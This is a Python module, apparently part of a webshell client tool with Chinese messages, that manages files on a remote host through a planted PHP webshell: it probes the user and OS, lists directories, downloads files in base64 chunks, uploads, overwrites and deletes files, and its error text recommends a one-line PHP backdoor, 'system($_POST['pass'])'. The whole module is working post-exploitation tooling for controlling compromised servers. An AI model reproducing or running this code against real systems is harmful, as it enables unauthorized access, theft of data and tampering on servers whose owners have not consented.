"""Remote file management over a PHP WebShell.

Supports command-pass-through and eval-style one-liners, on both POSIX and
Windows targets. All requests go through :mod:`clients`; this module contains no
Qt code. Remote sessions are runtime-only and never persisted.
"""

from __future__ import annotations

import base64
import ntpath
import posixpath
import re
import shlex
import threading
from dataclasses import dataclass
from pathlib import Path
from clients import ShellResult, WebShellClient
from domain.models import Asset
from domain.shell_utils import (
    is_windows_identity,
    parse_path,
    powershell_command,
    powershell_quote,
)
from services.log_service import get_logger
from services.os_probe import detect_platform, probe_client, probe_os

_log = get_logger("files")

_CHUNK_SIZE = 3000
_READ_CHUNK_SIZE = 512 * 1024
_MAX_PREVIEW_BYTES = 2 * 1024 * 1024
_OK = "__:O"
_ERR = "__:E"

_CWD_COMMAND = "pwd"
_WINDOWS_DRIVES_COMMAND = "fsutil fsinfo drives"

_LIST_TIMEOUT = 60.0
_STAT_TIMEOUT = 30.0
_TRANSFER_TIMEOUT = 120.0

_EVAL_SHELL_MESSAGE = (
    "目标 WebShell 使用了 eval(system(...)) 结构，命令输出会被再次当作 "
    "PHP 解析，导致文件操作出现 Parse error。文件管理需要命令直传型 Shell，"
    "例如 <?php system($_POST['pass']); ?>，或使用本工具生成的 Simple Shell。"
)


def _is_eval_shell_error(output: str) -> bool:
    lowered = output.lower()
    return "parse error" in lowered and (
        "unexpected" in lowered or "eval()'d code" in lowered
    )


class FileServiceError(RuntimeError):
    """A remote file operation failed."""


class FileTooLargeError(FileServiceError):
    """A text preview exceeded the editor size limit."""

    def __init__(self, size: int, limit: int) -> None:
        self.size = size
        self.limit = limit
        super().__init__(
            f"文件大小 {size} 字节，超过编辑器预览上限 {limit} 字节；请使用下载"
        )


@dataclass(slots=True, frozen=True)
class FileEntry:
    name: str
    path: str
    is_dir: bool


@dataclass(slots=True)
class FileConnectionInfo:
    username: str
    mode: str
    platform: str
    root: str
    latency_ms: int
    os_info: str = ""


def _decode_base64(output: str) -> bytes:
    compact = "".join(output.replace("\ufeff", "").split())
    if not compact:
        return b""
    padding = "=" * (-len(compact) % 4)
    try:
        return base64.b64decode(compact + padding, validate=True)
    except Exception as exc:
        raise FileServiceError(f"无法解析远端 Base64 数据：{exc}") from exc


class FileService:
    """Stateful remote file session for one asset."""

    def __init__(self, asset: Asset) -> None:
        self.asset = asset
        self._state_lock = threading.RLock()
        self._op_lock = threading.RLock()
        self._epoch = 0
        self._client: WebShellClient | None = None
        self._mode = "eval"
        self._platform = "posix"
        self._username = ""
        self._root = ""
        self._connected = False

    # ---------- state ----------
    @property
    def connected(self) -> bool:
        with self._state_lock:
            return self._connected

    @property
    def mode(self) -> str:
        with self._state_lock:
            return self._mode

    @property
    def platform(self) -> str:
        with self._state_lock:
            return self._platform

    @property
    def username(self) -> str:
        with self._state_lock:
            return self._username

    @property
    def root(self) -> str:
        with self._state_lock:
            return self._root

    def _path_module(self):
        return ntpath if self.platform == "windows" else posixpath

    def join(self, directory: str, name: str) -> str:
        return self._path_module().join(directory, name)

    def parent(self, path: str) -> str:
        return self._path_module().dirname(path)

    def basename(self, path: str) -> str:
        return self._path_module().basename(path)

    # ---------- connection ----------
    def connect(self) -> FileConnectionInfo:
        with self._state_lock:
            old_client = self._client
            self._epoch += 1
            epoch = self._epoch
            self._client = None
            self._username = ""
            self._root = ""
            self._connected = False
        if old_client is not None:
            old_client.stop_traffic()

        try:
            client, mode, username, user_result = probe_client(self.asset)
        except Exception as exc:
            raise FileServiceError(str(exc)) from exc
        platform = (
            "windows"
            if is_windows_identity(username)
            else detect_platform(client)
        )
        root, root_elapsed = self._probe_root(client, platform)
        try:
            os_info = probe_os(client, platform)
        except Exception:
            os_info = ""

        with self._state_lock:
            if epoch != self._epoch:
                raise FileServiceError("连接已取消")
            self._client = client
            self._mode = mode
            self._platform = platform
            self._username = username
            self._root = root
            self._connected = True
        _log.info(
            "文件连接 [%s]：模式=%s 平台=%s 根目录=%s",
            self.asset.name,
            mode,
            platform,
            root,
        )
        client.start_traffic()
        return FileConnectionInfo(
            username=username,
            mode=mode,
            platform=platform,
            root=root,
            latency_ms=user_result.elapsed_ms + root_elapsed,
            os_info=os_info,
        )

    def _probe_root(self, client: WebShellClient, platform: str) -> tuple[str, int]:
        elapsed = 0
        try:
            if platform == "windows":
                result = self._run_client(client, "cd")
                elapsed += result.elapsed_ms
                root = parse_path(result.output)
            else:
                result = self._run_client(client, _CWD_COMMAND)
                elapsed += result.elapsed_ms
                root = parse_path(result.output)
        except FileServiceError:
            root = ""
        if not root:
            root = "C:\\" if platform == "windows" else "/"
        return root, elapsed

    def disconnect(self) -> None:
        with self._state_lock:
            client = self._client
            was_connected = self._connected
            self._epoch += 1
            self._connected = False
            self._client = None
        if client is not None:
            client.stop_traffic()
        if was_connected:
            _log.info("文件断开 [%s]", self.asset.name)
            self._username = ""
            self._root = ""

    def filesystem_roots(self) -> list[str]:
        """List filesystem roots: every drive on Windows, ``/`` on POSIX."""
        _client, platform, root, _epoch = self._snapshot()
        if platform != "windows":
            return ["/"]
        try:
            output = self._execute(
                _WINDOWS_DRIVES_COMMAND, timeout=_STAT_TIMEOUT
            )
        except FileServiceError:
            output = ""
        roots = {
            letter.upper() + ":\\"
            for letter in re.findall(r"([A-Za-z]):[\\/]", output)
        }
        if not roots:
            drive = ntpath.splitdrive(root)[0]
            if drive:
                roots.add(drive.rstrip("\\") + "\\")
        return sorted(roots, key=str.casefold)

    # ---------- request helpers ----------
    @staticmethod
    def _run_client(
        client: WebShellClient, command: str, timeout: float | None = None
    ) -> ShellResult:
        result = client.run_command(command, timeout=timeout)
        if result.status_code is None:
            raise FileServiceError(result.error or "WebShell 请求失败")
        if _is_eval_shell_error(result.output):
            raise FileServiceError(_EVAL_SHELL_MESSAGE)
        if not result.ok and not result.output.strip():
            raise FileServiceError(result.error or f"HTTP {result.status_code}")
        return result

    def _snapshot(self) -> tuple[WebShellClient, str, str, int]:
        with self._state_lock:
            if not self._connected or self._client is None:
                raise FileServiceError("文件会话尚未连接")
            return self._client, self._platform, self._root, self._epoch

    def _execute(self, command: str, timeout: float | None = None) -> str:
        client, _platform, _root, epoch = self._snapshot()
        with self._op_lock:
            result = self._run_client(client, command, timeout=timeout)
            with self._state_lock:
                if epoch != self._epoch:
                    raise FileServiceError("会话已关闭")
            return result.output

    # ---------- directory listing ----------
    def list_directory(self, path: str) -> list[FileEntry]:
        _client, platform, _root, _epoch = self._snapshot()
        if platform == "windows":
            script = (
                f"gci -lit {powershell_quote(path)} -Fo "
                "| % { $_.Mode[0] + [char]9 + $_.Name }"
            )
            command = powershell_command(script)
        else:
            command = f"ls -A1p -- {shlex.quote(path)}"

        output = self._execute(command, timeout=_LIST_TIMEOUT)
        entries: list[FileEntry] = []
        for raw_line in output.splitlines():
            line = raw_line.rstrip("\r").lstrip("\ufeff")
            if not line:
                continue
            if platform == "windows":
                if "\t" not in line:
                    continue
                kind, name = line.split("\t", 1)
                kind = kind.strip()
                name = name.strip()
                if kind not in ("d", "-", "l") or not name:
                    continue
                is_dir = kind == "d"
            else:
                name = line.strip()
                is_dir = name.endswith("/")
                name = name.rstrip("/")
                if not name:
                    continue
            entries.append(
                FileEntry(
                    name=name,
                    path=self.join(path, name),
                    is_dir=is_dir,
                )
            )
        if output.strip() and not entries:
            raise FileServiceError(output.strip()[:300])
        entries.sort(key=lambda item: (not item.is_dir, item.name.casefold()))
        _log.info(
            "列出目录 [%s]：%s（%d 项）",
            self.asset.name,
            path,
            len(entries),
        )
        return entries

    # ---------- read ----------
    @staticmethod
    def _size_command(platform: str, path: str) -> str:
        if platform == "windows":
            return powershell_command(
                f"(gi -lit {powershell_quote(path)}).Length"
            )
        return f"wc -c<{shlex.quote(path)}"

    def _file_size_with(
        self, client: WebShellClient, platform: str, path: str
    ) -> int:
        result = self._run_client(
            client,
            self._size_command(platform, path),
            timeout=_STAT_TIMEOUT,
        )
        for line in result.output.splitlines():
            text = line.strip()
            if text.isdigit():
                return int(text)
        raise FileServiceError(
            result.output.strip()[:300] or "无法读取远端文件大小"
        )

    @staticmethod
    def _range_command(
        platform: str, path: str, offset: int, length: int
    ) -> str:
        if platform == "windows":
            quoted = powershell_quote(path)
            script = (
                f"$f=[IO.File]::OpenRead({quoted});$f.Position={offset};"
                f"$b=[byte[]]::new({length});"
                f"try{{$n=$f.Read($b,0,{length})}}finally{{$f.Close()}};"
                "[Convert]::ToBase64String($b,0,$n)"
            )
            return powershell_command(script)
        quoted = shlex.quote(path)
        return (
            f"tail -c +{offset + 1} -- {quoted}"
            f"|head -c{length}|base64"
        )

    def _read_range_with(
        self,
        client: WebShellClient,
        platform: str,
        path: str,
        offset: int,
        length: int,
    ) -> bytes:
        result = self._run_client(
            client,
            self._range_command(platform, path, offset, length),
            timeout=_TRANSFER_TIMEOUT,
        )
        return _decode_base64(result.output)

    def _check_epoch(self, epoch: int) -> None:
        with self._state_lock:
            if epoch != self._epoch:
                raise FileServiceError("会话已关闭")

    def read_bytes(
        self, path: str, max_bytes: int | None = None
    ) -> bytes:
        client, platform, _root, epoch = self._snapshot()
        with self._op_lock:
            size = self._file_size_with(client, platform, path)
            if max_bytes is not None and size > max_bytes:
                raise FileTooLargeError(size, max_bytes)
            if size == 0:
                return b""
            parts: list[bytes] = []
            offset = 0
            while offset < size:
                length = min(_READ_CHUNK_SIZE, size - offset)
                chunk = self._read_range_with(
                    client, platform, path, offset, length
                )
                if not chunk:
                    break
                parts.append(chunk)
                offset += len(chunk)
                self._check_epoch(epoch)
            return b"".join(parts)

    def read_text(
        self, path: str, max_bytes: int = _MAX_PREVIEW_BYTES
    ) -> str:
        data = self.read_bytes(path, max_bytes=max_bytes)
        _log.info(
            "读取文件 [%s]：%s（%d 字节）",
            self.asset.name,
            path,
            len(data),
        )
        if data.startswith((b"\xff\xfe", b"\xfe\xff")):
            return data.decode("utf-16", errors="replace")
        for encoding in ("utf-8-sig", "gbk", "latin-1"):
            try:
                return data.decode(encoding)
            except UnicodeDecodeError:
                continue
        return data.decode("utf-8", errors="replace")

    def download_to_local(
        self,
        path: str,
        local_path: str | Path,
        progress=None,
    ) -> int:
        """Download a remote file in chunks and atomically write it locally."""
        client, platform, _root, epoch = self._snapshot()
        local = Path(local_path)
        temp = local.with_name(local.name + ".part")
        with self._op_lock:
            size = self._file_size_with(client, platform, path)
            try:
                with temp.open("wb") as handle:
                    offset = 0
                    while offset < size:
                        length = min(_READ_CHUNK_SIZE, size - offset)
                        chunk = self._read_range_with(
                            client, platform, path, offset, length
                        )
                        if not chunk:
                            break
                        handle.write(chunk)
                        offset += len(chunk)
                        self._check_epoch(epoch)
                        if progress is not None:
                            progress(offset, size)
                temp.replace(local)
                _log.info(
                    "下载文件 [%s]：%s -> %s（%d 字节）",
                    self.asset.name,
                    path,
                    local,
                    size,
                )
                return size
            except Exception:
                temp.unlink(missing_ok=True)
                raise

    # ---------- write ----------
    def write_text(self, path: str, text: str) -> None:
        self.write_bytes(path, text.encode("utf-8"))

    def write_bytes(self, path: str, data: bytes) -> None:
        client, platform, _root, epoch = self._snapshot()
        chunks = [
            data[index : index + _CHUNK_SIZE]
            for index in range(0, len(data), _CHUNK_SIZE)
        ] or [b""]

        with self._op_lock:
            for index, chunk in enumerate(chunks):
                encoded = base64.b64encode(chunk).decode("ascii")
                if platform == "windows":
                    command = self._windows_write_command(
                        path, encoded, append=index > 0
                    )
                else:
                    command = self._posix_write_command(
                        path, encoded, append=index > 0
                    )
                result = self._run_client(
                    client, command, timeout=_TRANSFER_TIMEOUT
                )
                if _OK not in result.output:
                    raise FileServiceError(
                        result.output.strip()[:300] or "写入远端文件失败"
                    )
                with self._state_lock:
                    if epoch != self._epoch:
                        raise FileServiceError("会话已关闭")
        _log.info(
            "写入文件 [%s]：%s（%d 字节）",
            self.asset.name,
            path,
            len(data),
        )

    @staticmethod
    def _windows_write_command(path: str, encoded: str, append: bool) -> str:
        quoted_path = powershell_quote(path)
        if append:
            script = (
                f"$b=[Convert]::FromBase64String('{encoded}');"
                f"$f=[IO.File]::Open({quoted_path},"
                "[IO.FileMode]::Append,[IO.FileAccess]::Write);"
                "try{$f.Write($b,0,$b.Length)}finally{$f.Close()};"
                f"'{_OK}'"
            )
        else:
            script = (
                f"$b=[Convert]::FromBase64String('{encoded}');"
                f"[IO.File]::WriteAllBytes({quoted_path},$b);"
                f"'{_OK}'"
            )
        return powershell_command(script)

    @staticmethod
    def _posix_write_command(path: str, encoded: str, append: bool) -> str:
        operator = ">>" if append else ">"
        return (
            f"printf %s '{encoded}'|base64 -d{operator}{shlex.quote(path)}"
            f"&&echo {_OK}||echo {_ERR}"
        )

    # ---------- delete ----------
    def delete_file(self, path: str) -> None:
        _client, platform, _root, _epoch = self._snapshot()
        if platform == "windows":
            script = (
                f"try{{ri -lit {powershell_quote(path)} -Fo -EA Stop;"
                f"'{_OK}'}}catch{{'{_ERR}'+$_.Exception.Message}}"
            )
            command = powershell_command(script)
        else:
            command = (
                f"rm -f -- {shlex.quote(path)} 2>&1"
                f"&&echo {_OK}||echo {_ERR}"
            )
        output = self._execute(command, timeout=_STAT_TIMEOUT)
        if _OK not in output:
            raise FileServiceError(output.strip()[:300] or "删除远端文件失败")
        _log.info("删除文件 [%s]：%s", self.asset.name, path)
